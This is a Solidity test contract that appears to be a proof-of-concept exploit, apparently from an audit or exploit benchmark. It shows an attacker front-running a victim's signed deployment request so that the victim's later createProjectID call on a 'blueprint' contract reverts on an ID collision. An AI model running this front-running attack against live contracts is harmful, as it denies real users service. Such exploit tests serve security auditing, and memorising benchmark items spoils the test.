// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_190_L05_r1 is ExhibitHarness {
    uint256 internal constant PK = 0xA11CE;
    address internal victim;
    address internal attacker;
    address internal otherUser;

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xBEEF);
        otherUser = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 T = 2000;
        vm.warp(T);

        // before: another user creates a project in the same block
        vm.prank(otherUser);
        bool okBefore = _probe("createProjectID", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertTrue(okBefore, "before probe failed");

        // attacker relays victim's signed deployment request for the projectId victim would generate
        bytes32 P = keccak256(abi.encodePacked(T, victim, block.chainid));
        bytes memory sig = _signDeployment(P, "proposal", "app.crestal.network");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(P, "proposal", "app.crestal.network", sig);

        // after: victim's fresh createProjectID collides
        vm.prank(victim);
        bool okAfter = _probe("createProjectID", address(blueprint), abi.encodeCall(blueprint.createProjectID, ()));
        assertFalse(okAfter, "after probe should revert due to collision");
    }

    function _signDeployment(bytes32 projectId, string memory proposal, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
